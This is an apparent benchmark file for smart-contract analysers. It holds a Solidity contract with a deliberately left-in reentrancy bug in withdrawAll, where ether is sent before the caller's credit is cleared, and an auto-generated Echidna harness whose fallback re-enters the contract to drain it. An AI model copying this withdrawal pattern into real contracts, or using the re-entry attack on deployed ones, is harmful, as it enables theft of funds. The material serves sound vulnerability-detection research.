/*
 * @source: https://github.com/ConsenSys/evm-analyzer-benchmark-suite
 * @author: Suhabe Bugrara
 * @vulnerable_at_lines: 18
 */

pragma solidity ^0.4.19;

contract ReentrancyDAO {
    mapping (address => uint) credit;
    uint balance;

    function withdrawAll() public {
        uint oCredit = credit[msg.sender];
        if (oCredit > 0) {
            balance -= oCredit;
            // <yes> <report> REENTRANCY
            bool callResult = msg.sender.call.value(oCredit)();
            require (callResult);
            credit[msg.sender] = 0;
        }
    }

    function deposit() public payable {
        credit[msg.sender] += msg.value;
        balance += msg.value;
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
contract EchidnaHarness {
    ReentrancyDAO public dao;
    uint256 public deposited;
    uint256 public withdrawn;

    constructor() public payable {
        dao = new ReentrancyDAO();
        dao.deposit.value(1 ether)(); // attacker deposits 1 ETH
        deposited = 1 ether;
    }

    function attack() public {
        dao.withdrawAll();
        // an honest depositor can never withdraw more than it deposited
        assert(withdrawn <= deposited); // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(dao).balance >= 1 ether) {
            dao.withdrawAll(); // re-enter before balance is decremented
        }
    }
}
